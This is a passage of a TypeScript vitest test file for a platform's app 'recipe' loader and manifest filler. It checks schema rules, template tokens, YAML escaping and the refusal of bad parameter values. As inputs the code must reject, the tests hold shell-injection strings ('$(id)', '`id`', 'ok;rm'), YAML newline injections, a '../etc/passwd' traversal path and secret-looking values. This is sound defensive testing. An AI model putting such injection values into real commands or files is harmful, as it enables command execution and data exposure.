// Run: mise exec -- npx vitest run recipes/recipes.test.ts
// The recipe format: the loader's rules both ways, one
// broken recipe per rule (recipes/testdata/invalid/) and its one line, the filler's tokens, blocks and escaping under
// hostile values, the Atlas format fixture against apps/atlas.yaml, the catalog, and where a recipe may come from.
import assert from "node:assert/strict";
import { cpSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterAll, describe, test } from "vitest";

import { loadConfig } from "../config/load.ts";
import { siteUrl } from "../generator/records.ts";
import { settingsFrom } from "../manifest/settings.ts";
import { looksLikeSecretName, normalize, parseYaml, secretValueReason as manifestSecretValue } from "../manifest/validate.ts";
import { buildCatalog, catalogText, CATALOG_FILE, readCatalog } from "./catalog.ts";
import {
  checkParams,
  EMAIL_PATTERN,
  FillError,
  fillTemplate,
  headerLine,
  headerOf,
  HOST_PATTERN,
  keyAsEnvName,
  looksLikeSecretParam,
  originOf,
  compilePattern,
  matchPattern,
  paramValueProblem,
  patternChars,
  patternFirst,
  patternProblem,
  renderManifest,
  scanTemplate,
  FORBIDDEN_CHAR,
  FORBIDDEN_SET,
  secretValueReason,
  SHELL_UNSAFE,
  setHas,
  setOverlap,
  SHELL_SET,
  VALUE_UNSAFE_SET,
  yamlString,
} from "./fill.ts";
import type { FillContext, FillRecipe, InstallerInput, ParamDef } from "./fill.ts";
import {
  checkRecipeSchema,
  leadingDashProblem,
  findRecipe,
  listRecipes,
  loadRecipe,
  RECIPES_DIR,
  renderInstall,
  schemaProblems,
  shellProblem,
  unsupportedReason,
} from "./recipes.ts";

const here = (path: string) => fileURLToPath(new URL(path, import.meta.url));
const CLOUD = loadConfig({ path: here("../generator/platform.json") });
const LOCAL = loadConfig({ path: here("../examples/config/local.json") });
const SETTINGS = settingsFrom(CLOUD);
const INVALID = here("./testdata/invalid");
const ATLAS = here("./testdata/atlas");
const work = mkdtempSync(join(tmpdir(), "offmenu-recipes-"));
afterAll(() => rmSync(work, { recursive: true, force: true }));
let counter = 0;
const fresh = (name: string) => join(work, `${name}-${++counter}`);
/** A copy of recipes/headers named `name`, in a scratch folder, changed by `edit`. */
function headersCopy(name: string, edit: (dir: string) => void = () => {}): string {
  const dir = join(fresh("copy"), name);
  cpSync(here("./headers"), dir, { recursive: true });
  const recipe = join(dir, "recipe.yaml");
  writeFileSync(recipe, readFileSync(recipe, "utf8").replace("name: headers", `name: ${name}`));
  edit(dir);
  return dir;
}
const edit = (file: string, from: string | RegExp, to: string) => {
  const text = readFileSync(file, "utf8");
  assert.ok(typeof from === "string" ? text.includes(from) : from.test(text), `${file} holds ${from}`);
  writeFileSync(file, text.replace(from, to));
};
const CONTEXT: FillContext = { domain: "offmenu.localhost", profile: "local", localPort: 80, podRange: "10.244.0.0/16", filesProject: "example-project" };
const input = (over: Partial<InstallerInput> = {}): InstallerInput => ({
  name: "demo",
  owner: "alice@example.com",
  groups: [],
  users: [],
  everyone: false,
  serviceAccounts: [],
  params: {},
  ...over,
});

// ---------------------------------------------------------------------------------------------

describe("the loader's rules, one broken recipe each", () => {
  // Each folder of recipes/testdata/invalid/ breaks one rule only, and gives exactly this one line.
  const EXPECTED: [string, string][] = [
    // Sign-in settings, blocks, patterns, a leading -, an inherited key.
    ["pattern-wide-quote", 'recipe.yaml: parameters.word.pattern: admits "\'". A parameter value may hold no quote, no newline and no control character.'],
    [
      "pattern-wide-shell",
      'manifest.yaml: command[]: {{param.word}} may not stand in a command: its pattern admits "　". A value in a command may hold no space and none of ;&|$`\'"\\<>(){}*?![]#, and may not start an argument with -.',
    ],
    ["block-in-identity", "manifest.yaml: line 12: is in identity; a block may add lines only to env, egress.hosts, secrets."],
    ["block-opens-field", "manifest.yaml: line 12: opens the field egress inside an #@if block; a block holds only lines with a value of their own."],
    [
      "if-inherited",
      "recipe.yaml: secrets.SESSION_KEY.if: constructor is not an optional parameter of this recipe. The secret exists only when an optional parameter (no default, not required) is set.",
    ],
    [
      "param-leading-dash",
      "manifest.yaml: command[]: {{param.greeting}} may not stand in a command: its pattern admits a value that starts with -, which reads as an option. A value in a command may hold no space and none of ;&|$`'\"\\<>(){}*?![]#, and may not start an argument with -.",
    ],
    [
      "pattern-nested",
      'recipe.yaml: parameters.greeting.pattern: can match "a" two ways: a run of a repeated item may stop before it or take it; what follows must start with characters the run cannot take. A pattern is written in the recipe pattern format, so it is fast on any input.',
    ],
    [
      "pattern-overlap",
      'recipe.yaml: parameters.greeting.pattern: can match "a" two ways: a run of a repeated item may stop before it or take it; what follows must start with characters the run cannot take. A pattern is written in the recipe pattern format, so it is fast on any input.',
    ],
    [
      "pattern-unbounded",
      "recipe.yaml: parameters.greeting.pattern: uses +; give a bound instead, such as {1,20}. A pattern is written in the recipe pattern format, so it is fast on any input.",
    ],
    [
      "setting-from-param",
      "manifest.yaml: env.WHOAMI_TRUSTED: {{param.trusted}} fills a sign-in setting (signIn.settings). Only {{podRange}}, {{origin}}, {{host}}, or '{{group}}' as the whole value, may stand there: an installer must not change how the tool trusts the header or its own login.",
    ],
    [
      "setting-in-block",
      "manifest.yaml: line 9: env.WHOAMI_TRUST is a sign-in setting (signIn.settings) inside an #@if block. A sign-in setting is always there.",
    ],
    [
      "allowpath-readme",
      "recipe.yaml: image.allowPaths[0]: etc/ssl/private/server.key is not explained in README.md's Image section. Give the reason for each allowed path there, as `etc/ssl/private/server.key`.",
    ],
    [
      "block-param-default",
      "manifest.yaml: line 8: #@if param.greeting: greeting is not an optional parameter. A block's parameter has no default and is not required.",
    ],
    ["block-unclosed", 'manifest.yaml: line 8: #@if param.greeting has no #@end. A block is "#@if param.<key>" and "#@end" on lines of their own, not nested.'],
    ["bucket-not-set", "manifest.yaml: bucket: {{bucket}} is used, so the template sets bucket: true."],
    [
      "digest-not-sha256",
      "recipe.yaml: image.digest: has the wrong format (got \"sha512:c4717a8d1f0134a7444e24f881160e033991f23027c6c5a9a...). The image's digest, sha256:<64 lowercase hex>: install never pulls by tag.",
    ],
    [
      "forbidden-field",
      "manifest.yaml: uses: may not be in a recipe template. A recipe calls no other app (uses), workers renew by pull request (renewedOn), platform is the portal's, llm and mcp are not built.",
    ],
    [
      "format-unknown",
      "recipe.yaml: format: must be 1 (got 2). The recipe format, 1. A recipe with a later format needs a newer platform repository: update this repository (git pull).",
    ],
    ["group-not-required", "manifest.yaml: env.WHOAMI_NAME: {{group}} needs access.requireGroup: true in recipe.yaml."],
    [
      "header-no-identity",
      "recipe.yaml: signIn.headers: lists X-User-Id, but the template has no identity.id: true. Envoy sends X-User-Id only to an app whose manifest asks for it.",
    ],
    [
      "header-not-identity",
      'recipe.yaml: signIn.headers[0]: must be one of: X-User, X-User-Id, X-User-Groups (got "X-Forwarded-User"). Only the identity headers Envoy sets from the verified token and removes from a client\'s request.',
    ],
    ["installer-field", "manifest.yaml: owner: is set by install, not by the recipe. The installer owns name, description, owner, coOwner, source, access."],
    ["name-mismatch", "recipe.yaml: name: is other-name, but the folder is name-mismatch. A recipe's name equals its folder's name."],
    [
      "no-amd64",
      "recipe.yaml: image.platforms: must list \"linux/amd64\". The platforms the author checked in the image's index: linux/amd64, which every recipe lists (the cloud's nodes), and linux/arm64.",
    ],
    ["no-digest", "recipe.yaml: image.digest: is required. The image's digest, sha256:<64 lowercase hex>: install never pulls by tag."],
    [
      "optional-no-block",
      'manifest.yaml: env.WHOAMI_NAME: {{param.greeting}}: greeting is optional, so it stands only inside an "#@if param.<key>" block. Give it a default, or put the line in a block.',
    ],
    ["param-bad-default", "recipe.yaml: parameters.greeting.default: must be a whole number in decimal. A word the page shows."],
    ["param-pattern-quote", 'recipe.yaml: parameters.greeting.pattern: admits "\'". A parameter value may hold no quote, no newline and no control character.'],
    ["param-secret-name", "recipe.yaml: parameters.apiKey: looks like the name of a secret. A secret is never a parameter: declare it under secrets (tier 1)."],
    [
      "readme-section",
      'README.md: ## headings: heading 12 is "Checked", expected "Limits". Required, in this order: What it is, Upstream, Image, Sign-in, Data, Settings, Tier and credentials, Outbound calls, Install, After install, Upgrade and remove, Limits, Checked.',
    ],
    [
      "secrets-mismatch",
      "recipe.yaml: secrets: names SESSION_KEY, but the template's secrets (every optional parameter set) are OTHER_KEY. They are the same names (with if: for a name inside an #@if block).",
    ],
    ["secrets-tier0", "recipe.yaml: secrets: the template is tier 0. Only a tier 1 recipe has secrets; a tier 0 tool keeps its own keys in its own data."],
    ["setting-not-in-env", "recipe.yaml: signIn.settings[0]: WHOAMI_TRUST_HEADER is not in the template's env. Each setting is an env line of manifest.yaml."],
    [
      "short-digest",
      'recipe.yaml: image.digest: has the wrong format (got "sha256:c4717a8d1f01"). The image\'s digest, sha256:<64 lowercase hex>: install never pulls by tag.',
    ],
    [
      "tag-in-repository",
      'recipe.yaml: image.repository: has the wrong format (got "docker.io/traefik/whoami:v1.12.0"). The image\'s repository, <registry host>/<path> in lower case with no tag and no digest, such as docker.io/grafana/grafana.',
    ],
    [
      "template-invalid",
      "manifest.yaml: env.API_TOKEN: API_TOKEN looks like the name of a secret; list it in secrets (tier 1) and set its value with offmenu secret set, never in the manifest",
    ],
    ["token-in-comment", "manifest.yaml: line 3: {{owner}} is in a comment. A token stands only inside a single-quoted value."],
    [
      "token-in-tier",
      "manifest.yaml: tier: {{name}} may not stand here. A token fills only values inside env, command, processes.*.command, release.command and egress.hosts.",
    ],
    [
      "token-shell",
      'manifest.yaml: command[]: {{param.greeting}} may not stand in a command: its pattern admits " ". A value in a command may hold no space and none of ;&|$`\'"\\<>(){}*?![]#, and may not start an argument with -.',
    ],
    [
      "token-unknown",
      "manifest.yaml: env.WHOAMI_NAME: {{nosuch}} is not a token. Tokens: {{name}}, {{owner}}, {{host}}, {{origin}}, {{group}}, {{podRange}}, {{bucket}} and {{param.<key>}} for this recipe's parameters.",
    ],
    [
      "token-unquoted",
      "manifest.yaml: env.WHOAMI_NAME: {{name}} is not inside a single-quoted value. Write the whole value in single quotes ('...'), so the filler can escape what it puts in.",
    ],
    [
      "tools-unlisted",
      "README.md: tools/check.sh: is not in a table row of README.md. List every tools/ file in a table, with what it does; install never runs it.",
    ],
    ["type-static", "manifest.yaml: type: must be container. A recipe runs an upstream image."],
    [
      "unexpected-file",
      "Dockerfile: (file): is not part of a recipe. A recipe folder holds recipe.yaml, manifest.yaml, README.md and an optional tools/ folder, nothing else.",
    ],
    [
      "unknown-field",
      "recipe.yaml: image.healthcheck: is not an allowed field. Allowed: repository, tag, digest, platforms, allowPaths, sizeLimitMiB, smokeTest.",
    ],
  ];

  test("every fixture is listed here, and each gives exactly its one line (the cloud and the local configuration alike)", () => {
    assert.deepEqual(readdirSync(INVALID).sort(), EXPECTED.map(([name]) => name).sort());
    for (const settings of [SETTINGS, settingsFrom(LOCAL)])
      for (const [name, line] of EXPECTED) {
        const { loaded, errors } = loadRecipe(join(INVALID, name), { settings });
        assert.equal(loaded, null, name);
        assert.deepEqual(errors, [`recipes/testdata/invalid/${name}/${line}`], name);
      }
  });

  test("the acceptance's two refusals are one line each: an unpinned image and an unknown field", () => {
    const tagOnly = headersCopy("demo", (dir) => edit(join(dir, "recipe.yaml"), /  digest: sha256:[0-9a-f]{64}\n/, ""));
    assert.deepEqual(loadRecipe(tagOnly, { settings: SETTINGS, label: "recipes/demo" }).errors, [
      "recipes/demo/recipe.yaml: image.digest: is required. The image's digest, sha256:<64 lowercase hex>: install never pulls by tag.",
    ]);
    const unknown = headersCopy("demo", (dir) => edit(join(dir, "recipe.yaml"), "  platforms:\n", "  healthcheck: /\n  platforms:\n"));
    assert.deepEqual(loadRecipe(unknown, { settings: SETTINGS, label: "recipes/demo" }).errors, [
      "recipes/demo/recipe.yaml: image.healthcheck: is not an allowed field. Allowed: repository, tag, digest, platforms, allowPaths, sizeLimitMiB, smokeTest.",
    ]);
  });

  test("the other ways an image is unpinned or not runnable: a digest of another length, upper case, a tag of latest, no platform", () => {
    for (const [from, to, path] of [
      [/digest: sha256:[0-9a-f]{64}/, `digest: sha256:${"A".repeat(64)}`, "image.digest"],
      [/digest: sha256:[0-9a-f]{64}/, `digest: sha256:${"a".repeat(65)}`, "image.digest"],
      [/digest: sha256:[0-9a-f]{64}/, "digest: c4717a8d1f0134a7444e24f881160e033991f23027c6c5a9a3f8fd22e70d1d44", "image.digest"],
      ["tag: v1.12.0", "tag: latest", "image.tag"],
      ["repository: docker.io/traefik/whoami", "repository: docker.io/traefik/whoami@sha256:abc", "image.repository"],
      ["    - linux/amd64\n    - linux/arm64\n", "    - linux/amd64\n    - linux/arm/v7\n", "image.platforms[1]"],
    ] as [string | RegExp, string, string][]) {
      const dir = headersCopy("demo", (d) => edit(join(d, "recipe.yaml"), from, to));
      const { errors } = loadRecipe(dir, { settings: SETTINGS, label: "recipes/demo" });
      assert.equal(errors.length, 1, errors.join("\n"));
      assert.ok(errors[0].startsWith(`recipes/demo/recipe.yaml: ${path}: `), errors[0]);
    }
  });

  test("the folder: a link where a file belongs, a link in tools/, a missing file, a folder that is a link", () => {
    const linked = headersCopy("demo", (dir) => {
      rmSync(join(dir, "manifest.yaml"));
      symlinkSync(here("./headers/manifest.yaml"), join(dir, "manifest.yaml"));
    });
    assert.match(loadRecipe(linked, { settings: SETTINGS, label: "l" }).errors.join("\n"), /^l\/manifest\.yaml: \(file\): is not a regular file/);
    const tool = headersCopy("demo", (dir) => {
      mkdirSync(join(dir, "tools"));
      symlinkSync("/etc/hosts", join(dir, "tools", "hosts"));
    });
    assert.match(loadRecipe(tool, { settings: SETTINGS, label: "l" }).errors.join("\n"), /^l\/tools\/hosts: \(file\): is not a regular file/);
    const missing = headersCopy("demo", (dir) => rmSync(join(dir, "README.md")));
    assert.deepEqual(loadRecipe(missing, { settings: SETTINGS, label: "l" }).errors, [
      "l/README.md: (file): is missing. A recipe folder holds recipe.yaml, manifest.yaml and README.md.",
    ]);
    const target = headersCopy("demo");
    const link = join(fresh("link"), "demo");
    mkdirSync(join(link, ".."), { recursive: true });
    symlinkSync(target, link);
    assert.match(loadRecipe(link, { settings: SETTINGS, label: "l" }).errors[0], /^l: \(folder\): is not a folder/);
    const listed = headersCopy("demo", (dir) => {
      mkdirSync(join(dir, "tools"));
      writeFileSync(join(dir, "tools", "check.sh"), "#!/bin/sh\n");
      edit(join(dir, "README.md"), "## Limits\n", "## Limits\n\n| File | What it does |\n| --- | --- |\n| `tools/check.sh` | prints a line |\n");
    });
    assert.deepEqual(loadRecipe(listed, { settings: SETTINGS, label: "l" }).errors, [], "a tools/ file in a table row is fine");
  });

  test("the rules the other way: every recipe of recipes/ and the Atlas fixture load with no line, in both profiles' settings", () => {
    assert.deepEqual(listRecipes(), ["grafana", "headers", "miniflux"]);
    for (const settings of [SETTINGS, settingsFrom(LOCAL)]) {
      for (const dir of [...listRecipes().map((n) => join(RECIPES_DIR, n)), ATLAS]) assert.deepEqual(loadRecipe(dir, { settings }).errors, [], dir);
    }
    const { loaded } = loadRecipe(ATLAS, { settings: SETTINGS });
    assert.deepEqual([loaded!.tier, loaded!.kind, loaded!.bucket, loaded!.identity], [1, "web", true, { id: true, groups: true }]);
    assert.deepEqual(loaded!.services, { postgres: 18, redis: 7, rabbitmq: 4 });
  });

  test("a recipe whose secrets match an #@if block loads; secrets the template lacks in either filling do not", () => {
    // Atlas: GITHUB_* only with githubAppId (if:), in a block on it.
    const atlas = join(fresh("atlas"), "atlas");
    cpSync(ATLAS, atlas, { recursive: true });
    edit(
      join(atlas, "recipe.yaml"),
      "    if: githubAppId\n    description: The GitHub app's webhook secret.",
      "    description: The GitHub app's webhook secret.",
    );
    const { errors } = loadRecipe(atlas, { settings: SETTINGS, label: "a" });
    assert.deepEqual(errors, [
      "a/recipe.yaml: secrets: names ENCRYPTION_KEY, SERVER_SESSION_SECRET, AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, GITHUB_WEBHOOK_SECRET, but the template's secrets (no optional parameter set) are ENCRYPTION_KEY, SERVER_SESSION_SECRET, AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY. They are the same names (with if: for a name inside an #@if block).",
    ]);
    const badIf = join(fresh("atlas"), "atlas");
    cpSync(ATLAS, badIf, { recursive: true });
    edit(
      join(badIf, "recipe.yaml"),
      "    if: githubAppId\n    description: The GitHub app's webhook secret.",
      "    if: tenantHost\n    description: The GitHub app's webhook secret.",
    );
    assert.match(
      loadRecipe(badIf, { settings: SETTINGS, label: "a" }).errors[0],
      /secrets\.GITHUB_WEBHOOK_SECRET\.if: tenantHost is not an optional parameter/,
    );
  });

  test("signIn: settings must be env lines; headers must match identity exactly; a worker has no sign-in", () => {
    const groups = join(fresh("atlas"), "atlas");
    cpSync(ATLAS, groups, { recursive: true });
    edit(join(groups, "recipe.yaml"), "    - X-User-Groups\n", "");
    assert.match(
      loadRecipe(groups, { settings: SETTINGS, label: "a" }).errors[0],
      /signIn\.headers: does not list X-User-Groups, but the template sets identity\.groups: true/,
    );
    const none = headersCopy("demo", (dir) => edit(join(dir, "recipe.yaml"), "signIn:\n  mode: none\n", "signIn:\n  mode: none\n  headers:\n    - X-User\n"));
    assert.match(loadRecipe(none, { settings: SETTINGS, label: "l" }).errors[0], /^l\/recipe\.yaml: signIn\.headers: is not allowed\. With signIn\.mode none/);
  });
});

describe("the schema", () => {
  test("closed at every level, and only keywords the checker implements", () => {
    assert.deepEqual(schemaProblems(), []);
    assert.deepEqual(schemaProblems({ type: "object", properties: { a: { type: "object" } }, additionalProperties: false }), [
      "#/properties/a: an object that is not closed (additionalProperties: false)",
    ]);
    assert.deepEqual(schemaProblems({ type: "string", format: "uri" }), ["#: unsupported keyword format"]);
  });

  test("a recipe's name follows the manifest's app name rules, testdata and the reserved names refused", () => {
    const manifest = JSON.parse(readFileSync(here("../manifest/schema.json"), "utf8")).$defs.appName;
    const recipe = JSON.parse(readFileSync(here("./schema.json"), "utf8")).properties.name;
    assert.equal(recipe.pattern, manifest.pattern);
    assert.deepEqual([recipe.minLength, recipe.maxLength], [manifest.minLength, manifest.maxLength]);
    assert.deepEqual(recipe.allOf[0].not.enum, [...manifest.allOf[0].not.enum, "testdata"]);
    assert.deepEqual(recipe.allOf[1].not, manifest.allOf[1].not);
    const base = parseYaml(readFileSync(here("./headers/recipe.yaml"), "utf8"));
    for (const name of ["whoami", "testdata", "offmenu-x", "Headers", "a"])
      assert.ok(
        checkRecipeSchema({ ...base, name }).some((p) => p.path === "name"),
        name,
      );
  });

  test("every field at every level refuses an unknown key", () => {
    const base = parseYaml(readFileSync(here("../recipes/testdata/atlas/recipe.yaml"), "utf8")) as Record<string, any>;
    const cases: [string, (r: Record<string, any>) => void][] = [
      ["extra", (r) => (r.extra = 1)],
      ["upstream.extra", (r) => (r.upstream.extra = 1)],
      ["image.extra", (r) => (r.image.extra = 1)],
      ["signIn.extra", (r) => (r.signIn.extra = 1)],
      ["access.extra", (r) => (r.access.extra = 1)],
      ["parameters.tenantHost.extra", (r) => (r.parameters.tenantHost.extra = 1)],
      ["secrets.ENCRYPTION_KEY.extra", (r) => (r.secrets.ENCRYPTION_KEY.extra = 1)],
      ["parameters.Bad_key", (r) => (r.parameters.Bad_key = r.parameters.tenantHost)],
      ["secrets.lower", (r) => (r.secrets.lower = r.secrets.ENCRYPTION_KEY)],
    ];
    for (const [path, change] of cases) {
      const copy = structuredClone(base);
      change(copy);
      const problems = checkRecipeSchema(copy);
      assert.deepEqual(
        problems.map((p) => p.path),
        [path],
        JSON.stringify(problems),
      );
    }
    assert.deepEqual(checkRecipeSchema(base), []);
  });

  test("the combinations the schema holds: values with enum only, pattern with string only, required without default, bytes with generate only", () => {
    const base = parseYaml(readFileSync(here("../recipes/testdata/atlas/recipe.yaml"), "utf8")) as Record<string, any>;
    const changes: [(r: Record<string, any>) => void, RegExp][] = [
      [(r) => (r.parameters.tenantHost.values = ["a"]), /parameters\.tenantHost\.values: is not allowed\. values goes with type enum only/],
      [(r) => (r.parameters.tenantHost.pattern = "^a$"), /parameters\.tenantHost\.pattern: is not allowed\. pattern goes with type string only/],
      [(r) => (r.parameters.tenantHost.default = "example.com"), /parameters\.tenantHost\.default: is not allowed\. A required parameter has no default/],
      [(r) => delete r.parameters.githubAppSlug.pattern, /parameters\.githubAppSlug\.pattern: is required/],
      [(r) => (r.secrets.AWS_ACCESS_KEY_ID.bytes = 32), /secrets\.AWS_ACCESS_KEY_ID\.bytes: is not allowed/],
      [(r) => delete r.secrets.ENCRYPTION_KEY.encoding, /secrets\.ENCRYPTION_KEY\.encoding: is required/],
      [(r) => delete r.signIn.settings, /signIn\.settings: is required/],
      [(r) => (r.signIn.autoCreate = false), /signIn\.autoCreate: must be true/],
      [(r) => (r.image.sizeLimitMiB = 4096), /image\.sizeLimitMiB: must be at most 2048/],
      [(r) => (r.image.allowPaths = ["../etc/passwd"]), /image\.allowPaths\[0\]/],
    ];
    for (const [change, pattern] of changes) {
      const copy = structuredClone(base);
      change(copy);
      const lines = checkRecipeSchema(copy).map((p) => `${p.path}: ${p.message}`);
      assert.equal(lines.length, 1, lines.join("\n"));
      assert.match(lines[0], pattern);
    }
  });
});

describe("the filler", () => {
  const RECIPE: FillRecipe = {
    name: "demo",
    version: 1,
    summary: "A demo.",
    parameters: {
      role: { description: "A role.", type: "enum", values: ["Viewer", "Editor"], default: "Viewer" },
      greeting: { description: "A word.", type: "string", pattern: "^[A-Za-z0-9 ,.-]{1,40}$" },
      port: { description: "A port.", type: "integer", default: "8080" },
      site: { description: "A site.", type: "url" },
      contact: { description: "Someone.", type: "email" },
      relay: { description: "A host.", type: "host" },
    },
  };
  const TEMPLATE = [
    "# demo",
    "tier: 0",
    "type: container",
    "port: 8080",
    "command:",
    "  - /app",
    "  - '--port={{param.port}}'",
    "env:",
    "  ROLE: '{{param.role}}'",
    "  ORIGIN: '{{origin}}/'",
    "#@if param.greeting",
    "  GREETING: '{{param.greeting}}'",
    "#@end",
    "resources: small",
    "",
  ].join("\n");

  test("tokens are found with the field they fill: env, a command, a process's command, release, egress, compact lists too", () => {
    const { places, blocks } = scanTemplate(
      [
        "env:",
        "  A: '{{name}}'",
        "command:",
        "- '{{owner}}'",
        "processes:",
        "  worker:",
        "    command:",
        "      - '{{host}}'",
        "release:",
        "  command:",
        "  - 'x{{origin}}'",
        "egress:",
        "  hosts:",
        "    - '{{bucket}}.storage.googleapis.com'",
        "#@if param.x",
        "tier: '{{podRange}}' # {{group}}",
        "#@end",
        "",
      ].join("\n"),
    );
    assert.deepEqual(
      places.map((p) => [p.token, p.path, p.quoted, p.block]),
      [
        ["name", "env.A", true, null],
        ["owner", "command[]", true, null],
        ["host", "processes.worker.command[]", true, null],
        ["origin", "release.command[]", true, null],
        ["bucket", "egress.hosts[]", true, null],
        ["podRange", "tier", true, "x"],
        ["group", "tier", false, "x"],
      ],
    );
    assert.deepEqual(blocks, [{ param: "x", start: 16, end: 17 }]);
  });

  test("blocks: kept when their parameter is set, dropped when not; nested, open, stray and unknown directives refused", () => {
    const on = fillTemplate(
      TEMPLATE,
      { origin: "http://demo.offmenu.localhost", "param.role": "Viewer", "param.port": "8080", "param.greeting": "hi" },
      RECIPE,
    );
    assert.ok(on.includes("  GREETING: 'hi'") && !on.includes("#@"));
    const off = fillTemplate(TEMPLATE, { origin: "http://demo.offmenu.localhost", "param.role": "Viewer", "param.port": "8080" }, RECIPE);
    assert.ok(!off.includes("GREETING"));
    for (const [text, pattern] of [
      ["#@if param.a\n#@if param.b\n#@end\n#@end\n", /blocks do not nest/],
      ["#@if param.a\nx: 1\n", /has no #@end/],
      ["#@end\n", /#@end with no #@if/],
      ["  #@if param.a\n", /unknown directive/],
      ["#@else\n", /unknown directive/],
    ] as [string, RegExp][])
      assert.throws(() => scanTemplate(text), pattern);
  });

  test("a token outside a single-quoted value, in a comment, in a field a value may not fill, or unknown: refused at fill time too", () => {
    const values = { name: "demo" };
    for (const text of [
      "tier: {{name}}\n",
      'env:\n  A: "{{name}}"\n',
      "# {{name}}\n",
      "tier: '{{name}}'\n",
      "env:\n  A: '{{nope}}'\n",
      "env:\n  A: '{{name}' \n",
      "env:\n  A: 'x' # {{name}}\n",
    ])
      assert.throws(
        () => fillTemplate(text, values, RECIPE),
        (e: unknown) => e instanceof FillError && e.code === "template",
        text,
      );
  });

  test("hostile parameter values: quotes, newlines, control and invisible characters, YAML syntax, {{, very long, secret-looking: each refused with one line", () => {
    const greeting = RECIPE.parameters!.greeting;
    const free: FillRecipe = { ...RECIPE, parameters: { ...RECIPE.parameters, greeting: { ...greeting, pattern: "^[ -~]{1,200}$" } } };
    for (const value of [
      "it's",
      'say "hi"',
      "a\nkind: Secret",
      "a\r\nb",
      "a\u0000b",
      "a\u001bb",
      "a​b",
      "a‮b",
      "{{owner}}",
      "x}}",
      "y".repeat(1025),
      "-----BEGIN PRIVATE KEY-----",
      "Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MGFiY2RlZmdo",
      "postgres://user:pass@host/db",
      "",
    ]) {
      let error: unknown;
      try {
        checkParams(free, { greeting: value });
      } catch (e) {
        error = e;
      }
      assert.ok(error instanceof FillError && error.code === "param_invalid", JSON.stringify(value));
      assert.ok(!error.message.includes("\n"), "one line");
      assert.ok(error.message.length < 400, "the value is not repeated in full");
    }
    // YAML syntax that is no quote and no line break is only text inside the quoted value.
    for (const value of ["a: b", "- x", "# c", "[1, 2]", "&anchor *alias", "! tag | > %"]) {
      const out = renderManifest(
        free,
        "tier: 0\ntype: container\nport: 8080\nenv:\n  A: 'x'\n#@if param.greeting\n  G: '{{param.greeting}}'\n#@end\n",
        input({ params: { greeting: value } }),
        CONTEXT,
      );
      const parsed = parseYaml(out.text) as Record<string, any>;
      assert.equal(parsed.env.G, value);
      assert.deepEqual(Object.keys(parsed.env), ["A", "G"]);
    }
  });

  test("the types: enum, integer, email, host, url and string each refuse what does not fit; unknown and missing parameters", () => {
    const bad: [string, string][] = [
      ["role", "Admin"],
      ["port", "80a"],
      ["port", "1e3"],
      ["contact", "Alice@Example.com"],
      ["contact", "alice"],
      ["relay", "http://example.com"],
      ["relay", "10.0.0.1"],
      ["site", "https://example.com/?q=1"],
      ["site", "ftp://example.com"],
      ["site", "https://example.com/a b"],
      ["greeting", "ok;rm"],
    ];
    for (const [key, value] of bad)
      assert.throws(
        () => checkParams(RECIPE, { [key]: value }),
        (e: unknown) => e instanceof FillError && e.code === "param_invalid",
        `${key}=${value}`,
      );
    assert.throws(() => checkParams(RECIPE, { nope: "x" }), /has no such parameter/);
    const required: FillRecipe = { ...RECIPE, parameters: { must: { description: "Needed.", type: "host", required: true } } };
    assert.throws(
      () => checkParams(required, {}),
      (e: unknown) => e instanceof FillError && e.code === "param_required" && e.message === "--param must: is required. Needed.",
    );
    assert.deepEqual(checkParams(RECIPE, { contact: "bob@example.org", site: "https://example.com/x" }), {
      role: "Viewer",
      port: "8080",
      site: "https://example.com/x",
      contact: "bob@example.org",
    });
  });

  test("a value that stands in a command may hold no space and no shell syntax, checked on the value, whatever the loader said", () => {
    const recipe: FillRecipe = { name: "demo", version: 1, summary: "A demo.", access: { requireGroup: true } };
    const text = "tier: 0\ntype: container\nport: 8080\ncommand:\n  - /app\n  - '--group={{group}}'\n";
    assert.throws(
      () => renderManifest(recipe, text, input({ groups: ["team a"] }), CONTEXT),
      (e: unknown) => e instanceof FillError && /stands in a command/.test(e.message),
    );
    for (const value of ["a;b", "$(id)", "`id`", "a|b", "a&b", "a>b", "a*", "a?", "a!b", "a\\b", "a#b", "a[b]"]) {
      assert.throws(() => fillTemplate("command:\n  - '{{name}}'\n", { name: value }, recipe), /stands in a command/, value);
    }
    assert.equal(fillTemplate("command:\n  - '{{name}}'\n", { name: "alice@example.com" }, recipe), "command:\n  - 'alice@example.com'\n");
  });

  test("the escaping: a ' in any value is doubled inside its quoted value, and the parsed value is the value", () => {
    const out = fillTemplate("env:\n  A: 'pre {{owner}} post'\n", { owner: "o'brien@example.com' x: 'y" }, RECIPE);
    assert.equal(out, "env:\n  A: 'pre o''brien@example.com'' x: ''y post'\n");
    assert.deepEqual(parseYaml(out), { env: { A: "pre o'brien@example.com' x: 'y post" } });
    const described = renderManifest(RECIPE, TEMPLATE, input({ description: "It's 'quoted': yes # no" }), CONTEXT);
    assert.equal((parseYaml(described.text) as Record<string, any>).description, "It's 'quoted': yes # no");
  });

  test("installer values that would end a line are refused before anything is rendered", () => {
    for (const over of [
      { description: "a\nplatform:" },
      { owner: "a@example.com\naccess:" },
      { groups: ["g\u0085"] },
      { coOwner: "b@example.com\r" },
      { params: { "bad-key": "x" } },
    ]) {
      assert.throws(() => renderManifest(RECIPE, TEMPLATE, input(over as Partial<InstallerInput>), CONTEXT), FillError, JSON.stringify(over));
    }
  });

  test("the manifest: the header line first, the installer's fields, access by default the owner (and the co-owner), no access for a worker", () => {
    const out = renderManifest(RECIPE, TEMPLATE, input({ coOwner: "bob@example.com", params: { greeting: "hello there" } }), CONTEXT);
    const lines = out.text.split("\n");
    assert.equal(
      lines[0],
      "# offmenu install demo (recipe version 1): offmenu install demo --name demo --owner alice@example.com --co-owner bob@example.com --param 'greeting=hello there'",
    );
    assert.deepEqual(headerOf(out.text), { recipe: "demo", version: 1 });
    const parsed = parseYaml(out.text) as Record<string, any>;
    assert.deepEqual(parsed.access, { users: ["alice@example.com", "bob@example.com"] });
    assert.deepEqual(parsed.source, { laptop: true });
    assert.equal(parsed.description, "A demo.");
    assert.equal(parsed.env.ORIGIN, "http://demo.offmenu.localhost/");
    assert.equal(parsed.command[1], "--port=8080");
    const groups = parseYaml(
